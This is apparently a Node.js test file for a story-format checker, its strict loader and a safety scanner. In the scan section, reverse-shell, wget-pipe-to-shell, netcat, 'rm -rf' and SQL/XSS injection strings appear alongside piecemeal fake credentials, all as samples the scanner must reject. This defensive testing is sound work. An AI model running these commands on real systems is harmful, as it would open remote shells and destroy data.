// Tests for tools/story-check.mjs and blocks/story/load.mjs. Run: cd tools && npm run test:story
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import crypto from "node:crypto";
import { isDeepStrictEqual } from "node:util";
import { fileURLToPath } from "node:url";
import { checkStoryText, checkStory, scanText, JARGON } from "../../story-check.mjs";
import { parseStory, checkStoryPath, storyPathFrom, loadStory } from "../../../blocks/story/load.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.join(HERE, "../../..");
const read = (p) => fs.readFileSync(path.join(ROOT, p), "utf8");
const codes = (errors) => [...new Set(errors.map((e) => e.code))].sort();
const CASES = JSON.parse(read("tools/story/cases.json"));
const BASE_TEXT = read(CASES.base);
const BASE = parseStory(BASE_TEXT);

const GOOD = ["stories/demo-1.story.js", "stories/test/demo-1-shuffled.story.js", "stories/ops-change.story.js", "stories/nextflow-run.story.js", "stories/deploy-rollback.story.js"];

test("the good stories pass", () => {
  for (const f of GOOD) assert.deepEqual(checkStoryText(read(f), f), [], f);
});

// ---- one change per case ----

function setAt(doc, dotted, value) {
  const keys = dotted.split(".");
  let cur = doc;
  for (const k of keys.slice(0, -1)) cur = cur[k];
  cur[keys.at(-1)] = structuredClone(value);
}
function deleteAt(doc, dotted) {
  const keys = dotted.split(".");
  let cur = doc;
  for (const k of keys.slice(0, -1)) cur = cur[k];
  assert.ok(Object.hasOwn(cur, keys.at(-1)), "nothing to delete at " + dotted);
  delete cur[keys.at(-1)];
}
/** Count the leaf paths where two values differ (an added or removed object counts as one). */
function changes(a, b) {
  if (isDeepStrictEqual(a, b)) return 0;
  if (!a || !b || typeof a !== "object" || typeof b !== "object" || Array.isArray(a) !== Array.isArray(b)) return 1;
  const keys = new Set([...Object.keys(a), ...Object.keys(b)]);
  let n = 0;
  for (const k of keys) n += Object.hasOwn(a, k) && Object.hasOwn(b, k) ? changes(a[k], b[k]) : 1;
  return n;
}
/** Apply one case to the base. Returns {text, fileName}. Proves the case is exactly one change. */
function apply(c) {
  const ops = ["set", "delete", "raw", "fileName"].filter((k) => k in c);
  assert.equal(ops.length, 1, c.name + ": one kind of change");
  if (c.raw) {
    const [from, to] = c.raw;
    assert.equal(BASE_TEXT.split(from).length, 2, c.name + ": raw text must appear exactly once");
    return { text: BASE_TEXT.replace(from, to), fileName: "ops-change.story.js" };
  }
  if (c.fileName) return { text: BASE_TEXT, fileName: c.fileName };
  const doc = structuredClone(BASE);
  if (c.set) {
    assert.equal(Object.keys(c.set).length, 1, c.name + ": one path");
    const [[p, v]] = Object.entries(c.set);
    setAt(doc, p, v);
  } else deleteAt(doc, c.delete);
  assert.equal(changes(BASE, doc), 1, c.name + ": exactly one change");
  return { text: "window.STORY = " + JSON.stringify(doc, null, 2) + ";\n", fileName: "ops-change.story.js" };
}

for (const c of CASES.cases) {
  test("refuses: " + c.name + " -> " + c.code, () => {
    const { text, fileName } = apply(c);
    const got = codes(checkStoryText(text, fileName));
    assert.deepEqual(got, [c.code, ...(c.also || [])].sort(), c.name);
  });
}

for (const c of CASES.allowed) {
  test("allows: " + c.name, () => {
    const { text } = "set" in c || "delete" in c ? apply(c) : { text: BASE_TEXT };
    assert.deepEqual(checkStoryText(text, "ops-change.story.js"), []);
  });
}

// The approach is the last 4 wall s before the climax (player.approach): the lead-in keeps the running beat's line as the caption, then the
// last 2 wall s show the climax cause (when there is one). Ops: the climax is at 20, the approach starts at about 17.96, beat b4 (15) is running.
const opsDoc = (edit) => { const doc = JSON.parse(JSON.stringify(BASE)); edit(doc); return "window.STORY = " + JSON.stringify(doc, null, 2) + ";\n"; };
const anticipationHits = (text) => checkStoryText(text, "ops-change.story.js").filter((f) => f.code === "MOMENT_ANTICIPATION");

test("a calm line on screen in the lead-in is caught, also when the climax has a cause (the caption is still that line then)", () => {
  const text = opsDoc((doc) => {
    doc.beats[3].plain = "The engineer says it is fine, for the development account only.";
    doc.beats[4].moment.cause = "The agent set the new memory value, and tasks restart one at a time.";
  });
  const found = anticipationHits(text);
  assert.equal(found.length, 1); assert.equal(found[0].path, "beats.3.plain");
});

test("a calm beat that starts inside the lead-in is caught with a cause too; one far before the approach is fine", () => {
  const withCause = (doc) => { doc.beats[4].moment.cause = "The agent set the new memory value, and tasks restart one at a time."; };
  const mid = opsDoc((doc) => { withCause(doc); const m = JSON.parse(JSON.stringify(doc.beats[3])); m.id = "mid-lead"; m.t = 18.5; m.plain = "All clear for now."; doc.beats.splice(4, 0, m); });
  const found = anticipationHits(mid);
  assert.equal(found.length, 1); assert.equal(found[0].path, "beats.4.plain");
  const far = opsDoc((doc) => { withCause(doc); doc.beats[1].plain = "The engineer says it is fine so far."; }); // beat b2 at 6: gone long before the approach
  assert.deepEqual(anticipationHits(far), []);
});

test("a calm beat that starts in the last 2 wall s is not caught when the climax has a cause (the caption is the cause), and is when it has none", () => {
  const mk = (cause) => opsDoc((doc) => {
    if (cause) doc.beats[4].moment.cause = "The agent set the new memory value, and tasks restart one at a time.";
    else delete doc.beats[4].moment.cause;
    const m = JSON.parse(JSON.stringify(doc.beats[3])); m.id = "mid-window"; m.t = 19.8; m.plain = "All clear for now."; doc.beats.splice(4, 0, m);
  });
  assert.deepEqual(anticipationHits(mk(true)), []);
  const found = anticipationHits(mk(false));
  assert.equal(found.length, 1); assert.equal(found[0].path, "beats.4.plain");
});

test("a calm beat that starts inside the 0.5 s window before a climax is caught too", () => {
  const doc = JSON.parse(JSON.stringify(BASE));
  const climax = doc.beats[4], mid = JSON.parse(JSON.stringify(doc.beats[3]));
  delete mid.moment; mid.id = "mid-window"; mid.t = +(climax.t - 0.2).toFixed(2); mid.plain = "All clear for now.";
  doc.beats.splice(4, 0, mid);
  const text = "window.STORY = " + JSON.stringify(doc, null, 2) + ";\n";
  const found = checkStoryText(text, "ops-change.story.js").filter((f) => f.code === "MOMENT_ANTICIPATION");
  assert.equal(found.length, 1);
  assert.equal(found[0].path, "beats.4.plain");
});

test("the case list covers R2's ported cases", () => {
  const r2 = [...CASES.cases, ...CASES.allowed].filter((c) => c.from.startsWith("R2") && !c.from.includes("positive"));
  assert.equal(r2.length, 33 + 8, "33 schema and 8 reference cases from R2 (one, two done beats, is now allowed)");
  assert.equal(Object.keys(BAD).length >= 7, true, "R2's 7 loader cases are files in story/bad/");
});

// ---- strict loader ----

const BAD = JSON.parse(read("tools/story/bad/expected.json")).files;
for (const [file, code] of Object.entries(BAD)) {
  test("loader refuses bad/" + file + " -> " + code, () => {
    const text = read("tools/story/bad/" + file);
    assert.notEqual(text, BASE_TEXT);
    assert.deepEqual(codes(checkStoryText(text, file)), [code]);
  });
}

test("loader: the 4 named negative tests exist", () => {
  for (const f of ["trailing-fetch.story.js", "comment-before.story.js", "second-statement.story.js", "story-source-line.story.js"]) {
    assert.ok(Object.hasOwn(BAD, f), f);
  }
});

test("loader never evaluates the file", () => {
  globalThis.__ran = false;
  const text = BASE_TEXT + "globalThis.__ran = true;\n";
  assert.throws(() => parseStory(text), { code: "WRAPPER" });
  assert.equal(globalThis.__ran, false);
});

test("loader: story paths", () => {
  for (const ok of ["/stories/demo-1.story.js", "/stories/test/demo-1-shuffled.story.js", "/stories/ops-change.story.js"]) checkStoryPath(ok);
  for (const bad of ["stories/demo-1.story.js", "//evil.example/stories/a.story.js", "https://evil.example/stories/a.story.js",
    "/stories/../secret.story.js", "/stories/%2e%2e/a.story.js", "/stories/a.story.js?x=1", "/stories/a.story.js#x", "/other/a.story.js",
    "/stories/A.story.js", "/stories/a.js", "/stories\\a.story.js", "/stories/a.story.js\n"]) {
    assert.throws(() => checkStoryPath(bad), { code: "PATH" }, bad);
  }
  assert.equal(storyPathFrom(""), "/stories/demo-1.story.js");
  assert.equal(storyPathFrom("?story=/stories/ops-change.story.js"), "/stories/ops-change.story.js");
  assert.throws(() => storyPathFrom("?story=https://evil.example/a.story.js"), { code: "PATH" });
});

test("loader: loadStory reads through the given reader only", async () => {
  const seen = [];
  const story = await loadStory("/stories/ops-change.story.js", async (p) => { seen.push(p); return BASE_TEXT; });
  assert.deepEqual(seen, ["/stories/ops-change.story.js"]);
  assert.equal(story.id, "ops-change");
  await assert.rejects(loadStory("/x/ops.story.js", async () => BASE_TEXT), { code: "PATH" });
  await assert.rejects(loadStory("/stories/a.story.js", async () => { throw new Error("404"); }), { code: "READ" });
});

// ---- safety scan ----

// The M2 critic's 9 samples (Issue #6). Built from pieces, so this file holds nothing that looks like a real secret.
const CRITIC = {
  "aws key": "AKIA" + "IOSFODNN7EXAMPLE", "github token": "ghp_" + "0123456789abcdefghijklmnopqrstuvwxyzAB",
  "private key": "-----BEGIN OPENSSH " + "PRIVATE KEY-----", "password": "password: " + "hunter2",
  "arn": "arn:aws:iam::" + "123456789012:role/Admin", "jwt": "eyJhbGciOiJIUzI1NiJ9" + ".eyJzdWIiOiIxIn0.abc",
  "fetch": "fetch('https://x.example')", "script": "<script>alert(1)</script>", "rm": "rm -rf /",
};
test("scan catches the critic's 9 samples", () => {
  for (const [name, s] of Object.entries(CRITIC)) assert.ok(scanText(s).length > 0, name);
});

test("scan catches a 12-digit account id and a key split by a zero-width space", () => {
  assert.ok(scanText("Account 123456789012 owns it").includes("account id"));
  assert.ok(scanText("AKIA​IOSFODNN7EXAMPLE").length > 0);
});

// The M5 validator's samples (PR #12), built from pieces like the critic's.
const VALIDATOR = {
  "aws secret-key line": ["aws_secret_" + "access_key=" + "wJalrXUtnFEMI/K7MDENG/" + "bPxRfiCYEXAMPLEKEY", "secret value"],
  "s3 arn": ["arn:aws:s3:::" + "demo-bucket", "aws arn"],
  "SecretAccessKey in JSON": ['"SecretAccessKey": "' + "wJalrXUtnFEMI/K7MDENG/" + "bPxRfiCYEXAMPLEKEY" + '"', "secret value"],
  "awsSecretAccessKey in YAML": ["awsSecretAccessKey: " + "wJalrXUtnFEMI/K7MDENG/" + "bPxRfiCYEXAMPLEKEY", "secret value"],
  "bearer line": ["Authorization: Bearer " + "abcdefgh" + "0123456789XYZ", "bearer token"],
  "bearer with a colon": ["bearer:" + "abcdefgh" + "0123456789XYZ", "bearer token"],
  "bearer in a URL": ["?auth=Bearer%20" + "abcdefgh" + "0123456789XYZ", "bearer token"],
  "account id with dashes": ["Account " + "1234-5678" + "-9012 owns it", "account id with dashes or spaces"],
  "account id with spaces": ["Account " + "1234 5678" + " 9012 owns it", "account id with dashes or spaces"],
  "public ipv4 in text": ["It then called " + "54.239." + "28.85.", "public ipv4 address"],
};
test("scan catches the validator's samples", () => {
  for (const [name, [s, pattern]] of Object.entries(VALIDATOR)) assert.ok(scanText(s).includes(pattern), name);
});

test("scan leaves private and documentation addresses and version numbers alone", () => {
  for (const s of ["The node 172.20.0.5 and 10.20.1.15", "See 192.0.2.10 and 203.0.113.9", "Drupal 8.5.0 and Apache 2.4.25", "On 2026-11-27 at 10:00"]) {
    assert.deepEqual(scanText(s), [], s);
  }
});

test("scan keeps a plain sentence about a secret clean", () => {
  assert.deepEqual(scanText("The secret is kept in a vault"), []);
});

test("scan catches the zero-width and invisible characters", () => {
  for (const ch of ["­", "᠎", "​", "⁠", "⁡", "⁤", "ㅤ", "﻿", "‮", "⁦"]) {
    assert.ok(scanText("AKIA" + ch + "IOSFODNN7").includes("zero-width or bidi character"), "U+" + ch.charCodeAt(0).toString(16));
  }
});

test("a pasted 3-line block is refused as MULTILINE", () => {
  const doc = structuredClone(BASE);
  doc.beats[0].plain = ["first line of a pasted log", "second line", "third line"].join("\n");
  assert.deepEqual(codes(checkStory(doc)), ["MULTILINE"]);
});

test("invisible characters are refused", () => {
  for (const ch of ["­", "᠎", "⁡", "⁤", "ㅤ", "\ud800"]) {
    const doc = structuredClone(BASE);
    doc.beats[0].plain = "Reads" + ch + " the setting";
    assert.ok(codes(checkStory(doc)).includes("UNSAFE_CHAR"), "U+" + ch.charCodeAt(0).toString(16));
  }
});

test("IPv6: expanded before the range test", () => {
  for (const [ip, ok] of [["fc::1", false], ["fd:1:2:3:4:5:6:7", false], ["fd12:3456::1", true], ["2001:db8::15", true],
    ["2001:4860::8888", false], ["fc00::1::2", false]]) {
    const doc = structuredClone(BASE);
    doc.places.web.ip = ip;
    assert.equal(codes(checkStory(doc)).includes("IP_RANGE"), !ok, ip);
  }
});

// R2's 13 scan cases, each put in one beat text of the Ops story.
const R2_SCAN = {
  "aws key": "Uses AKIA" + "A".repeat(16), "password": "Log in with password " + "Hunter2!" + "2026", "token": "ghp" + "_" + "a1".repeat(12),
  "private key": "-----BEGIN " + "PRIVATE KEY-----", "dev tcp": "bash -i >& /dev/tcp/10.0.0.9/4444 0>&1",
  "wget pipe": "wget -qO- http://10.0.0.9/x | sh", "netcat": "nc -lvp 4444 -e /bin/sh", "substitution": "Then $(id) runs",
  "sql": "' or 1=1 --", "user info": "https://user:tok@host.invalid/x", "entity": "&#106;avascript", "handler": "x onerror=alert",
  "rm": "rm -rf the folder",
};
test("scan stops R2's 13 bad texts in a story", () => {
  for (const [name, s] of Object.entries(R2_SCAN)) {
    const doc = structuredClone(BASE);
    doc.beats[0].plain = s;
    assert.ok(codes(checkStory(doc)).includes("SCAN"), name);
  }
});

test("scan limit, kept visible on purpose: these unwanted sentences pass (a person must read every line)", () => {
  for (const s of ["The admin login is admin and the word is sunshine", "Send the request to the host ten dot zero dot zero dot nine"]) {
    const doc = structuredClone(BASE);
    doc.beats[0].plain = s;
    assert.deepEqual(checkStory(doc), [], s);
  }
});

test("scan passes every text of the good stories", () => {
  for (const f of GOOD) assert.deepEqual(checkStoryText(read(f), f).filter((e) => e.code === "SCAN"), [], f);
});

// ---- frozen schema ----

test("schema 1.0 is frozen: its sha256 equals the one in docs/STORY-FORMAT.md", () => {
  const sha = crypto.createHash("sha256").update(fs.readFileSync(path.join(ROOT, "schema/story-1.0.schema.json"))).digest("hex");
  const doc = read("docs/STORY-FORMAT.md");
  const m = /schema\/story-1\.0\.schema\.json` sha256: `([0-9a-f]{64})`/.exec(doc);
  assert.ok(m, "docs/STORY-FORMAT.md names the schema sha256");
  assert.equal(sha, m[1], "a changed schema is a new version: make a new file");
});

// ---- plain words in moments (goal 4 iteration 3) ----

test("moment jargon: the checker names the word and the field; the list is one exported constant", () => {
  assert.deepEqual([...JARGON], ["marker", "payload", "rce", "exploit", "poc", "cve", "shell", "injection", "deserialization", "0day"]);
  for (const word of JARGON) {
    const s = structuredClone(BASE);
    s.beats[4].moment.effect = "A " + word.toUpperCase() + " ran";
    const e = checkStory(s).filter((x) => x.code === "MOMENT_JARGON");
    assert.equal(e.length, 1, word);
    assert.ok(JSON.stringify(e[0]).includes(word) && JSON.stringify(e[0]).includes("beats.4.moment.effect"), word + ": " + JSON.stringify(e[0]));
  }
  const s = structuredClone(BASE);
  for (const plural of ["exploits", "Payloads", "SHELLS", "injections", "pocs", "cves", "rces", "0days"]) {
    s.beats[4].moment.effect = "The " + plural + " ran";
    assert.equal(checkStory(s).filter((x) => x.code === "MOMENT_JARGON").length, 1, plural);
  }
  s.beats[4].moment.effect = "shellfish and exploited and rcea and markerless"; // whole words and plurals only
  assert.deepEqual(checkStory(s).filter((x) => x.code === "MOMENT_JARGON"), []);
});

test("moment cause: 16 words is the limit, a different title is fine", () => {
  const s = structuredClone(BASE);
  s.beats[4].moment.cause = "word ".repeat(16).trim();
  assert.deepEqual(checkStory(s), []);
  s.beats[4].moment.aftermath = "word ".repeat(16).trim();
  assert.deepEqual(checkStory(s), []);
});

test("a calm beat that starts exactly where the anticipation starts is not shown when the climax has a cause, but is caught without one (Codex P2, PR 61)", () => {
  const edit = (cause) => opsDoc((doc) => {
    const climax = doc.beats[4], mid = JSON.parse(JSON.stringify(doc.beats[3]));
    delete mid.moment; mid.id = "at-boundary"; mid.t = +(climax.t - 0.5 * 1).toFixed(2); mid.plain = "The system is healthy.";
    if (cause) climax.moment.cause = "The agent set the new memory value, and tasks restart one at a time."; else delete climax.moment.cause;
    doc.beats.splice(4, 0, mid);
  });
  assert.deepEqual(anticipationHits(edit(true)), []);
  assert.equal(anticipationHits(edit(false)).length, 1);
});
